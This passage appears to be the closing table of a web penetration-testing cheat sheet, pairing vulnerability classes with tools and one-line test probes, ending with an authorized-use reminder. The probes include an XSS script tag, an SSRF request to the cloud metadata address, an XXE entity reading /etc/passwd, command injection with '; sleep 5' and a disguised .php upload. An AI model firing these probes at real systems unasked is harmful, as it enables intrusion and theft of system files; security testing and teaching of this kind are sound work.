|-------------------|-------------------|------------------------------------------------|
| SQL Injection     | sqlmap, Burp      | `'` in param → check for DB errors            |
| XSS               | dalfox, Burp      | `<script>alert(1)</script>` in input           |
| CSRF              | Burp              | Remove token → replay request                  |
| IDOR              | Burp, ffuf        | Change ID to another user's                    |
| SSRF              | Burp, curl        | `?url=http://169.254.169.254/`                 |
| Broken Auth       | Hydra, jwt_tool   | Brute-force / JWT alg:none                     |
| File Upload       | Burp, curl        | Upload .php with Content-Type: image/jpeg      |
| Misconfig         | nuclei, nikto     | Scan headers, exposed files, admin panels      |
| XXE               | Burp              | `SYSTEM "file:///etc/passwd"` in XML           |
| Command Injection | Burp, curl        | `; sleep 5` after legitimate input             |
| Data Exposure     | grep, trufflehog  | Grep JS files for secrets                      |

---

*Generated for educational and authorized professional use only.*
*Always test within scope. Get written permission. Stay ethical.*
